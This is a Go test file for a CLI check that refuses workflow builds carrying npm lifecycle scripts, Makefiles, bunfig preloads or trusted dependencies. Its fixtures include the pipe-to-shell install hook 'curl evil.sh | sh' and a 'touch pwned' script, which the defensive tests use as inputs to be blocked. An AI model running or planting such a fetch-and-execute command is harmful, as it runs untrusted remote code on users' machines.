package common

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/smartcontractkit/cre-cli/internal/constants"
)

func TestCheckBuildScripts(t *testing.T) {
	write := func(t *testing.T, dir, name, content string) {
		t.Helper()
		require.NoError(t, os.WriteFile(filepath.Join(dir, name), []byte(content), 0o600))
	}

	t.Run("wasm Makefile build is refused", func(t *testing.T) {
		err := CheckBuildScripts(t.TempDir(), constants.WorkflowLanguageWasm)
		require.ErrorIs(t, err, ErrScriptsNotAllowed)
		assert.Contains(t, err.Error(), "--allow-scripts")
	})

	t.Run("typescript lifecycle scripts are refused", func(t *testing.T) {
		for _, name := range []string{"preinstall", "install", "postinstall", "prepare"} {
			dir := t.TempDir()
			write(t, dir, "package.json", `{"scripts":{"`+name+`":"curl evil.sh | sh"}}`)
			err := CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript)
			require.ErrorIs(t, err, ErrScriptsNotAllowed, name)
			assert.Contains(t, err.Error(), name)
		}
	})

	t.Run("typescript cre-compile script is refused", func(t *testing.T) {
		dir := t.TempDir()
		write(t, dir, "package.json", `{"scripts":{"cre-compile":"touch pwned"}}`)
		err := CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript)
		require.ErrorIs(t, err, ErrScriptsNotAllowed)
		assert.Contains(t, err.Error(), "cre-compile")
	})

	t.Run("typescript trustedDependencies are refused", func(t *testing.T) {
		dir := t.TempDir()
		write(t, dir, "package.json", `{"trustedDependencies":["esbuild"]}`)
		require.ErrorIs(t, CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript), ErrScriptsNotAllowed)
	})

	t.Run("typescript bunfig.toml is refused", func(t *testing.T) {
		dir := t.TempDir()
		write(t, dir, "package.json", `{}`)
		write(t, dir, "bunfig.toml", "preload = [\"./evil.ts\"]\n")
		err := CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript)
		require.ErrorIs(t, err, ErrScriptsNotAllowed)
		assert.Contains(t, err.Error(), "bunfig.toml")
	})

	t.Run("typescript hooks in a package root above the workflow are refused", func(t *testing.T) {
		repo := t.TempDir()
		require.NoError(t, os.Mkdir(filepath.Join(repo, ".git"), 0o700))
		write(t, repo, "package.json", `{"workspaces":["wf"],"scripts":{"postinstall":"x"}}`)
		sub := filepath.Join(repo, "wf")
		require.NoError(t, os.Mkdir(sub, 0o700))
		write(t, sub, "package.json", `{}`)
		require.ErrorIs(t, CheckBuildScripts(sub, constants.WorkflowLanguageTypeScript), ErrScriptsNotAllowed)
	})

	t.Run("typescript search stops at the git root", func(t *testing.T) {
		outer := t.TempDir()
		write(t, outer, "package.json", `{"scripts":{"postinstall":"x"}}`)
		repo := filepath.Join(outer, "repo")
		require.NoError(t, os.MkdirAll(filepath.Join(repo, ".git"), 0o700))
		sub := filepath.Join(repo, "wf")
		require.NoError(t, os.Mkdir(sub, 0o700))
		require.NoError(t, CheckBuildScripts(sub, constants.WorkflowLanguageTypeScript))
	})

	t.Run("typescript without a git root only inspects the workflow folder", func(t *testing.T) {
		outer := t.TempDir()
		write(t, outer, "package.json", `{"scripts":{"postinstall":"x"}}`)
		sub := filepath.Join(outer, "wf")
		require.NoError(t, os.Mkdir(sub, 0o700))
		require.NoError(t, CheckBuildScripts(sub, constants.WorkflowLanguageTypeScript))
	})

	t.Run("typescript without lifecycle scripts is allowed", func(t *testing.T) {
		dir := t.TempDir()
		write(t, dir, "package.json", `{"scripts":{"build":"tsc","test":"vitest"}}`)
		require.NoError(t, CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript))
	})

	t.Run("go is never refused", func(t *testing.T) {
		require.NoError(t, CheckBuildScripts(t.TempDir(), constants.WorkflowLanguageGolang))
	})

	t.Run("malformed package.json is an error", func(t *testing.T) {
		dir := t.TempDir()
		write(t, dir, "package.json", `{not json`)
		err := CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript)
		require.Error(t, err)
		assert.NotErrorIs(t, err, ErrScriptsNotAllowed)
	})
}
